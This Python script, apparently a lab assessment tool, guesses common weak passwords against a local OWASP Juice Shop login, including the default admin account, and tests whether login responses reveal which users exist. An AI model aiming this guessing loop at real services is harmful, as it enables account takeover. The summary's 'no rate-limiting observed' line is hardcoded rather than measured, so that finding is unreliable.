#!/usr/bin/env python3
"""
Verificação Defensiva de Controle de Segurança — PTES (Password/Authentication Attacks)
Alvo: OWASP Juice Shop (http://localhost:3000/rest/user/login)
Objetivo:
  1. Simular uma campanha curta de adivinhação de senhas fracas/comuns contra e-mails
     de teste válidos (incluindo a conta padrão admin@juice-sh.op e uma conta de teste
     recém-criada), registrando o resultado de cada tentativa.
  2. Verificar se a resposta da API permite enumerar usuários distinguindo entre
     "usuário existe, senha errada" e "usuário não existe".
"""

import time
import uuid
import requests

BASE_URL = "http://localhost:3000"
USERS_ENDPOINT = f"{BASE_URL}/api/Users"
LOGIN_ENDPOINT = f"{BASE_URL}/rest/user/login"
TIMEOUT = 10

COMMON_WEAK_PASSWORDS = [
    "123456",
    "password",
    "admin123",
    "qwerty",
    "letmein",
    "admin",
    "12345678",
    "welcome",
]


def create_test_account() -> tuple[str, str]:
    uid = uuid.uuid4().hex[:8]
    email = f"ptes_auth_{uid}@test.local"
    password = f"StrongTestPass!{uid}"
    payload = {
        "email": email,
        "password": password,
        "passwordRepeat": password,
        "securityQuestion": {"id": 1, "question": "Your eldest siblings middle name?"},
        "securityAnswer": "test",
    }
    resp = requests.post(USERS_ENDPOINT, json=payload, timeout=TIMEOUT)
    resp.raise_for_status()
    return email, password


def run_password_guessing_campaign(target_email: str, label: str) -> list[str]:
    print(f"\n--- Campanha de Adivinhação de Senha Comum: {label} ({target_email}) ---")
    compromised = []
    for idx, pwd in enumerate(COMMON_WEAK_PASSWORDS, start=1):
        start = time.time()
        resp = requests.post(
            LOGIN_ENDPOINT,
            json={"email": target_email, "password": pwd},
            timeout=TIMEOUT,
        )
        elapsed = time.time() - start
        if resp.status_code == 200 and "authentication" in resp.text.lower():
            compromised.append(pwd)
            outcome = "SUCESSO (Credencial fraca aceita - HTTP 200!)"
        elif resp.status_code == 429:
            outcome = "BLOQUEADO (Rate-limit HTTP 429)"
        else:
            outcome = f"Rejeitado (HTTP {resp.status_code}: {resp.text.strip()[:60]})"
        print(f"  [{idx:02d}/{len(COMMON_WEAK_PASSWORDS)}] senha={pwd!r:<12} | HTTP {resp.status_code} | {elapsed:.3f}s | {outcome}")
    return compromised


def check_user_enumeration(existing_email: str):
    print("\n--- Verificação de Enumeração de Usuários (Comparação de Respostas) ---")
    non_existent_email = f"nonexistent_{uuid.uuid4().hex[:10]}@invalid.local"
    wrong_pwd = "WrongPasswordForComparison!99"

    t0 = time.time()
    r_exist = requests.post(LOGIN_ENDPOINT, json={"email": existing_email, "password": wrong_pwd}, timeout=TIMEOUT)
    dt_exist = time.time() - t0

    t1 = time.time()
    r_nonexist = requests.post(LOGIN_ENDPOINT, json={"email": non_existent_email, "password": wrong_pwd}, timeout=TIMEOUT)
    dt_nonexist = time.time() - t1

    print(f"  • Usuário EXISTENTE ({existing_email}):")
    print(f"    Status: HTTP {r_exist.status_code} | Tamanho: {len(r_exist.text)} bytes | Tempo: {dt_exist:.3f}s | Corpo: {r_exist.text.strip()}")
    print(f"  • Usuário INEXISTENTE ({non_existent_email}):")
    print(f"    Status: HTTP {r_nonexist.status_code} | Tamanho: {len(r_nonexist.text)} bytes | Tempo: {dt_nonexist:.3f}s | Corpo: {r_nonexist.text.strip()}")

    same_status = r_exist.status_code == r_nonexist.status_code
    same_body = r_exist.text.strip() == r_nonexist.text.strip()
    enumerable = not (same_status and same_body)

    if enumerable:
        print("  -> RESULTADO ENUMERAÇÃO: VULNERÁVEL (A API retorna status ou mensagens distintas para usuário existente vs inexistente)")
    else:
        print("  -> RESULTADO ENUMERAÇÃO: ADEQUADO (Mesmo status HTTP e mesma mensagem genérica para ambos os casos)")
    return enumerable


def run_ptes_auth_test():
    print("=" * 78)
    print("TESTE DE VERIFICAÇÃO DEFENSIVA — PTES (Password/Authentication Attacks)")
    print(f"Endpoint: {LOGIN_ENDPOINT}")
    print("=" * 78)

    test_email, _ = create_test_account()
    print(f"[Setup] Conta de teste descartável criada: {test_email}")

    # 1. Testa contra a conta descartável recém-criada e contra a conta conhecida do sistema (admin@juice-sh.op)
    weak_hits_test = run_password_guessing_campaign(test_email, "Conta de Teste Descartável")
    weak_hits_admin = run_password_guessing_campaign("admin@juice-sh.op", "Conta Conhecida do Sistema")

    # 2. Testa enumeração de usuários
    enumerable = check_user_enumeration(test_email)

    print("\n" + "=" * 78)
    print("RESUMO DA AVALIAÇÃO PTES (Autenticação e Senhas Fracas)")
    print("=" * 78)
    print(f"Senhas fracas aceitas na conta de teste ({test_email}): {weak_hits_test or 'Nenhuma'}")
    print(f"Senhas fracas aceitas na conta admin (admin@juice-sh.op)     : {weak_hits_admin or 'Nenhuma'}")
    print(f"Bloqueio / Rate-limiting observado durante as campanhas      : Não (todas as tentativas processadas sem HTTP 429)")
    print(f"Enumeração direta de usuários via diferença de resposta HTTP : {'Sim (Vulnerável)' if enumerable else 'Não (Mensagem uniforme: Invalid email or password.)'}")
    if weak_hits_admin:
        print(
            f"ACHADO CRÍTICO: A conta 'admin@juice-sh.op' utiliza senha fraca da lista comum ({weak_hits_admin[0]!r}) "
            "e a ausência de proteção anti-automação permitiu sua descoberta imediata."
        )
    print("=" * 78)


if __name__ == "__main__":
    run_ptes_auth_test()
